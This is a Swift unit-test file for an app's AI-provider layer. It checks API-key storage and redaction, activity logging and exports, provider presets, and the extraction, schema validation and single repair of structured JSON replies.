                        && LuskoAIError.notLoggedIn(sentence).logLabel == "notLoggedIn" && LuskoAIError.unsupported(sentence).logLabel == "unsupported", "\(n): labels carry no text")
    }

    private static func keyNeverInConfig(_ suite: TestSuite) {
        let n = "AIKeys.keyNeverInConfig"
        let store = LuskoInMemoryAIKeyStore()
        let manager = LuskoAIKeyManager(store: store)
        var config = LuskoAIFixtures.cloudConfig()
        try? manager.save("  \(LuskoAIFixtures.key)\n", for: config.providers[0])
        suite.expect(store.snapshot["remote"] == LuskoAIFixtures.key, "\(n): the (trimmed) key is in the key store")
        // The whole document, as written to config.json, and a UserDefaults suite, must not hold it.
        var doc = LuskoConfigDocument()
        doc.filerEntry = .config({ var f = FilerConfig(); f.ai = config; return f }())
        let written = String(decoding: (try? doc.serialized()) ?? Data(), as: UTF8.self)
        suite.expect(written.contains("remote") && !written.contains(LuskoAIFixtures.key) && !written.contains("SECRET"), "\(n): the serialized config.json has the provider but not the key")
        let suiteName = "vorss.tests.organizer-keys-\(UUID().uuidString)"
        let defaults = UserDefaults(suiteName: suiteName)!
        defaults.set(true, forKey: "mixer.organizer.enabled")
        suite.expect(!defaults.dictionaryRepresentation().description.contains(LuskoAIFixtures.key), "\(n): UserDefaults does not hold it")
        defaults.removePersistentDomain(forName: suiteName)
        // There is no field a key could be typed into.
        let typed = LuskoAIClientFixtures.decodeError(#"{"ai":{"providers":[{"id":"x","kind":"anthropic","apiKey":"sk-1"}]}}"#)
        suite.expect(typed?.contains("apiKey") == true, "\(n): an apiKey in config.json is a named error")
        // Saving an empty key deletes.
        try? manager.save("", for: config.providers[0])
        suite.expect(store.snapshot["remote"] == nil && !manager.hasKey(providerID: "remote"), "\(n): an empty save removes the key")
        config.providers[0].displayName = "Remote"
        suite.expect(!String(decoding: (try? LuskoAIHTTP.jsonBody((try? LuskoJSONValue.encoding(config)) ?? .null)) ?? Data(), as: UTF8.self).contains("sk-test"), "\(n): the provider config itself holds no key")
    }

    private static func hint(_ suite: TestSuite) {
        let n = "AIKeys.hintShowsOnlyLastFour"
        let store = LuskoInMemoryAIKeyStore()
        let manager = LuskoAIKeyManager(store: store)
        suite.expect(manager.hint(providerID: "p") == nil && !manager.hasKey(providerID: "p"), "\(n): no key, no hint")
        try? manager.save("sk-abcdef-1234a1b2", for: LuskoAIProviderConfig(id: "p", kind: .openAICompatible, baseURL: "https://models.example.test/v1"))
        suite.expect(manager.hint(providerID: "p") == "Key saved (ends …a1b2)", "\(n): the hint is exactly the last four: \(manager.hint(providerID: "p") ?? "nil")")
        suite.expect(manager.hint(providerID: "p")?.contains("abcdef") == false, "\(n): and never more")
    }

    private static func keychainShape(_ suite: TestSuite) {
        let n = "AIKeys.keychainItemShape"
        suite.expect(LuskoAIKeychainSpec.service(developerBuild: false) == "cloud.noet.lusko.ai" && LuskoAIKeychainSpec.service(developerBuild: true) == "cloud.noet.lusko.dev.ai",
                     "\(n): release and developer services are different")
        let item = LuskoAIKeychainSpec.newItem(service: "s", account: "claude", key: "k")
        suite.expect(item[kSecAttrSynchronizable as String] as? Bool == false, "\(n): never synchronized to iCloud Keychain")
        suite.expect(item[kSecAttrAccount as String] as? String == "claude" && (item[kSecValueData as String] as? Data) == Data("k".utf8)
                        && item[kSecAttrLabel as String] as? String == "Lusko — AI provider key", "\(n): account is the provider id, data is the key")
    }

    private static func activity(_ suite: TestSuite) {
        let n = "AIActivity.recordsMetadataNotContent"
        LuskoCountingURLProtocol.reset()
        let dir = LuskoRulesFixtures.scratch("ai-activity"); defer { LuskoRulesFixtures.remove(dir) }
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "remote")
        let gate = LuskoAIFixtures.cloudGate(keys: keys, log: LuskoAIActivityLog(directory: dir))
        var config = LuskoAIFixtures.cloudConfig(sendImages: true)
        config.privacy.logFileNames = true
        guard case .success(let provider) = gate.provider(config: config, capability: .text) else { suite.expect(false, "\(n): gate opens"); return }
        var request = LuskoAIFixtures.request("SECRET CONTENT of the invoice", schema: LuskoAIFixtures.answerSchema, images: [LuskoAIFixtures.jpeg])
        request.batchID = "batch-9"; request.fileCount = 3; request.fileNames = ["a.pdf", "b.pdf", "c.pdf"]
        _ = miAwait { try? await provider.complete(request) }
        let records = LuskoAIActivityLog(directory: dir).records()
        guard let r = records.first else { suite.expect(false, "\(n): a record was written"); return }
        suite.expect(records.count == 1 && r.provider == "remote" && r.batchID == "batch-9" && r.files == 3 && r.outcome == "ok" && r.error == nil, "\(n): one ok record for the batch: \(r)")
        // 17 bytes of system text + 29 of user text + 7 image bytes, worked by hand.
        suite.expect(r.bytesSent == 17 + 29 + 7 && r.imagesSent == 1 && r.kind == "vision" && r.imageMaxSide == 1_024, "\(n): bytesSent 53, one image, vision, side 1024: \(r.bytesSent)")
        suite.expect(r.fileNames == ["a.pdf", "b.pdf", "c.pdf"], "\(n): names logged while logFileNames is on")
        let raw = ((try? FileManager.default.contentsOfDirectory(atPath: dir.path)) ?? []).compactMap { try? String(contentsOfFile: dir.appendingPathComponent($0).path, encoding: .utf8) }.joined()
        suite.expect(!raw.contains("SECRET CONTENT") && !raw.contains(LuskoAIFixtures.key) && !raw.contains("answer"), "\(n): no prompt, no reply and no key on disk")
        // Names off.
        config.privacy.logFileNames = false
        guard case .success(let quiet) = gate.provider(config: config, capability: .text) else { return }
        _ = miAwait { try? await quiet.complete(request) }
        suite.expect(LuskoAIActivityLog(directory: dir).records().last?.fileNames == nil, "\(n): names omitted when logFileNames is off")
    }

    private static func exports(_ suite: TestSuite) {
        let n = "AIActivity.exportsAndKeyRedaction"
        let dir = LuskoRulesFixtures.scratch("ai-activity2"); defer { LuskoRulesFixtures.remove(dir) }
        let log = LuskoAIActivityLog(directory: dir)
        log.append(LuskoAIActivityRecord(at: Date(timeIntervalSince1970: 1_792_900_000), batchID: nil, provider: "p", model: "m", kind: "text", files: 2, bytesSent: 10,
                                         imagesSent: 0, imageMaxSide: nil, elapsed: 1.5, outcome: "error", error: "a, \"quoted\" problem", fileNames: ["x,y.pdf"]))
        let csv = log.exportCSV()
        suite.expect(csv.hasPrefix("at,batchID,provider,model,kind,files,bytesSent,imagesSent,imageMaxSide,elapsed,outcome,error,fileNames\n"), "\(n): CSV header")
        suite.expect(csv.contains("\"a, \"\"quoted\"\" problem\"") && csv.contains("\"x,y.pdf\""), "\(n): CSV quoting: \(csv)")
        suite.expect((try? JSONDecoder().decode([LuskoJSONValue].self, from: log.exportJSON()))?.count == 1, "\(n): JSON export is an array of one record")

        // A provider that echoes the key in its error body: neither the error nor the log may carry it.
        guard let server = LuskoFakeAIServer() else { suite.expect(false, "\(n): fake server starts"); return }
        defer { server.stop() }
        let keys = LuskoInMemoryAIKeyStore(); try? keys.write(LuskoAIFixtures.key, providerID: "ollama")
        var config = LuskoAIConfig(); config.enabled = true; config.textProvider = "ollama"
        config.providers = [LuskoAIProviderConfig(id: "ollama", kind: .openAICompatible, baseURL: server.base + "/v1", models: ["text": "echo-key"])]
        let gate = LuskoAIGate(keys: keys, log: log)
        guard case .success(let provider) = gate.provider(config: config, capability: .text) else { suite.expect(false, "\(n): gate opens"); return }
        let result: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await provider.complete(LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        guard case .failure(.http(let status, let body)) = result else { suite.expect(false, "\(n): 401 expected, got \(result)"); return }
        suite.expect(status == 401 && body.contains("bad credentials") && !body.contains("SECRET"), "\(n): the error body is shown with the key removed: \(body)")
        let everything = (try? FileManager.default.contentsOfDirectory(atPath: dir.path))?.compactMap { try? String(contentsOfFile: dir.appendingPathComponent($0).path, encoding: .utf8) }.joined() ?? ""
        suite.expect(everything.contains("401") && !everything.contains("SECRET") && !everything.contains(LuskoAIFixtures.key), "\(n): the log records the error but never the key")
    }

    private static func presets(_ suite: TestSuite) {
        let n = "AIPresets.allValidateAndStartUnconsented"
        var taken = Set<String>()
        for preset in LuskoAIProviderPreset.allCases {
            let config = preset.makeConfig(takenIDs: taken)
            taken.insert(config.id)
            suite.expect(config.consentedAt == nil && config.consentedEndpoint == nil && !config.sendImages, "\(n): \(preset.rawValue) starts with no consent and images off")
        }
        suite.expect(taken.count == LuskoAIProviderPreset.allCases.count, "\(n): every preset gets its own id")
        suite.expect(LuskoAIProviderPreset.ollama.makeConfig(takenIDs: ["ollama", "ollama2"]).id == "ollama3", "\(n): a taken id gets a number")
        suite.expect(LuskoAIProviderPreset.ollama.makeConfig(takenIDs: []).isLocal && LuskoAIProviderPreset.lmStudio.makeConfig(takenIDs: []).isLocal
                        && LuskoAIProviderPreset.vllm.makeConfig(takenIDs: []).isLocal, "\(n): Ollama, LM Studio and vLLM run on this Mac")
        suite.expect(!LuskoAIProviderPreset.openAI.makeConfig(takenIDs: []).isLocal && !LuskoAIProviderPreset.claudeCode.makeConfig(takenIDs: []).isLocal, "\(n): OpenAI and Claude Code are cloud")
        suite.expect(LuskoAIProviderPreset.claudeCode.makeConfig(takenIDs: []).models["text"] == "haiku", "\(n): Claude Code defaults to the haiku alias (D5)")
    }
}

// MARK: - Structured output

enum LuskoAIStructuredTests {
    /// A provider that plays back scripted replies and counts calls.
    final class Scripted: LuskoAIProvider, @unchecked Sendable {
        private let lock = NSLock()
        private var replies: [String]
        private(set) var calls: [LuskoAIRequest] = []
        init(_ replies: [String]) { self.replies = replies }
        var info: LuskoAIProviderInfo { LuskoAIProviderInfo(id: "s", kind: .openAICompatible, displayName: "s", isLocal: true, capabilities: [.text], models: [:]) }
        func complete(_ request: LuskoAIRequest) async throws -> LuskoAIResponse {
            lock.lock(); calls.append(request); let reply = replies.isEmpty ? "" : replies.removeFirst(); lock.unlock()
            return LuskoAIResponse(text: reply, json: nil, modelUsed: "s", usage: nil, elapsed: 0)
        }
        func test() async -> Result<String, LuskoAIError> { .success("ok") }
        func listModels() async throws -> [String] { [] }
        var callCount: Int { lock.lock(); defer { lock.unlock() }; return calls.count }
    }

    static func run(_ suite: TestSuite) {
        suite.run("Structured.extractJSON") { extract(suite) }
        suite.run("Structured.violations") { violations(suite) }
        suite.run("Structured.repairOnceThenFail") { repair(suite) }
        suite.run("Structured.passThroughWithoutSchema") { passThrough(suite) }
    }

    private static func extract(_ suite: TestSuite) {
        let n = "Structured.extractJSON"
        func answer(_ text: String) -> String? { LuskoAIStructured.extractJSON(text)?["answer"]?.stringValue }
        suite.expect(answer(#"{"answer":"a"}"#) == "a", "\(n): plain JSON")
        suite.expect(answer("```json\n{\"answer\":\"b\"}\n```") == "b", "\(n): fenced block")
        suite.expect(answer("Sure! Here you go: {\"answer\":\"c\"} Hope that helps.") == "c", "\(n): inside prose")
        suite.expect(answer(#"Look: {"answer":"d } still"} done"#) == "d } still", "\(n): a brace inside a string does not end it early")
        suite.expect(answer(#"{"answer":"e \" quote"}"#) == "e \" quote", "\(n): escaped quotes")
        suite.expect(answer("no json here") == nil && answer("") == nil && answer("{broken") == nil, "\(n): nothing to find")
        suite.expect(answer(#"{"nope": 1} {"answer":"f"}"#) == nil, "\(n): the FIRST object is taken, not the best one")
        suite.expect(LuskoAIStructured.extractJSON("[1,2,3]")?.arrayValue?.count == 3, "\(n): arrays too")
        suite.expect(LuskoAIStructured.extractJSON("42") == nil, "\(n): a bare number is not an answer")
    }

    private static func violations(_ suite: TestSuite) {
        let n = "Structured.violations"
        let schema = LuskoAISchema.object(["id": LuskoAISchema.integer, "folder": LuskoAISchema.string(enum: ["a", "fallback"]),
                                           "tags": LuskoAISchema.array(of: LuskoAISchema.string()), "sure": LuskoAISchema.boolean])
        func v(_ json: String) -> String? { LuskoAIStructured.violation(of: LuskoAIClientFixtures.value(json), schema: schema) }
        suite.expect(v(#"{"id":1,"folder":"a","tags":["x"],"sure":true}"#) == nil, "\(n): a valid value passes")
        suite.expect(v(#"{"id":1,"folder":"a","tags":[],"sure":false,"extra":1}"#)?.contains("unexpected \"extra\"") == true, "\(n): extra keys are refused")
        suite.expect(v(#"{"id":1,"folder":"a","tags":[]}"#)?.contains("missing \"sure\"") == true, "\(n): missing keys are named")
        suite.expect(v(#"{"id":1.5,"folder":"a","tags":[],"sure":true}"#)?.contains("$.id must be integer") == true, "\(n): 1.5 is not an integer")
        suite.expect(v(#"{"id":2.0,"folder":"a","tags":[],"sure":true}"#) == nil, "\(n): 2.0 is")
        suite.expect(v(#"{"id":1,"folder":"/etc","tags":[],"sure":true}"#)?.contains("one of a, fallback") == true, "\(n): the enum of allowed folders is enforced")
        suite.expect(v(#"{"id":1,"folder":"a","tags":["x",3],"sure":true}"#)?.contains("tags[1] must be string") == true, "\(n): array items are checked")
        suite.expect(v("[1]")?.contains("must be object") == true, "\(n): wrong top-level type")
    }

    private static func repair(_ suite: TestSuite) {
        let n = "Structured.repairOnceThenFail"
        let request = LuskoAIFixtures.request(schema: LuskoAIFixtures.answerSchema)
        // Valid first time: one call.
        let good = Scripted([#"{"answer":"ok"}"#])
        let first: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await LuskoAIStructured.complete(good, request)) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        suite.expect({ if case .success(let r) = first { return r.json?["answer"]?.stringValue == "ok" } else { return false } }() && good.callCount == 1, "\(n): a valid reply costs one call, json parsed")
        // Prose then valid: ONE repair, and the repair carries the bad reply and the problem.
        let fixable = Scripted(["I think it is fine.", #"{"answer":"fixed"}"#])
        let second: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await LuskoAIStructured.complete(fixable, request)) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        suite.expect({ if case .success(let r) = second { return r.json?["answer"]?.stringValue == "fixed" } else { return false } }(), "\(n): the repaired reply is used")
        suite.expect(fixable.callCount == 2, "\(n): exactly two calls, got \(fixable.callCount)")
        let retry = fixable.calls.last?.messages ?? []
        suite.expect(retry.count == 4 && retry[2].role == .assistant && retry[2].text == "I think it is fine." && retry[3].text.hasPrefix("Your previous reply was not valid JSON for this schema: "),
                     "\(n): the repair request quotes the bad reply and the problem: \(retry.map(\.text))")
        // Schema-invalid (extra key) is also repaired; still-invalid after the retry is badOutput, never a third call.
        let hopeless = Scripted([#"{"answer":"a","extra":1}"#, #"{"answer":7}"#, #"{"answer":"third"}"#])
        let third: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await LuskoAIStructured.complete(hopeless, request)) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        guard case .failure(.badOutput(let why)) = third else { suite.expect(false, "\(n): badOutput after the retry, got \(third)"); return }
        suite.expect(hopeless.callCount == 2 && why.contains("$.answer must be string"), "\(n): two calls only, and the last problem is reported: \(why)")
    }

    private static func passThrough(_ suite: TestSuite) {
        let n = "Structured.passThroughWithoutSchema"
        let provider = Scripted(["just words"])
        let result: Result<LuskoAIResponse, LuskoAIError> = miAwait { do { return .success(try await LuskoAIStructured.complete(provider, LuskoAIFixtures.request())) } catch let e as LuskoAIError { return .failure(e) } catch { return .failure(.cancelled) } }
        suite.expect({ if case .success(let r) = result { return r.text == "just words" && r.json == nil } else { return false } }() && provider.callCount == 1, "\(n): free text is returned untouched in one call")
    }
}

/// Small JSON helpers for the AI client cases (they used to come from Organizer's fixtures).
enum LuskoAIClientFixtures {
    static func value(_ json: String) -> LuskoJSONValue { (try? JSONDecoder().decode(LuskoJSONValue.self, from: Data(json.utf8))) ?? .null }

    /// The error text from decoding `json` as Filer's config, or nil when it decodes. The `ai` block is the part under test.
    static func decodeError(_ json: String) -> String? {
        do { _ = try JSONDecoder().decode(FilerConfig.self, from: Data(json.utf8)); return nil } catch { return LuskoConfigDocument.describe(error) }
    }
}
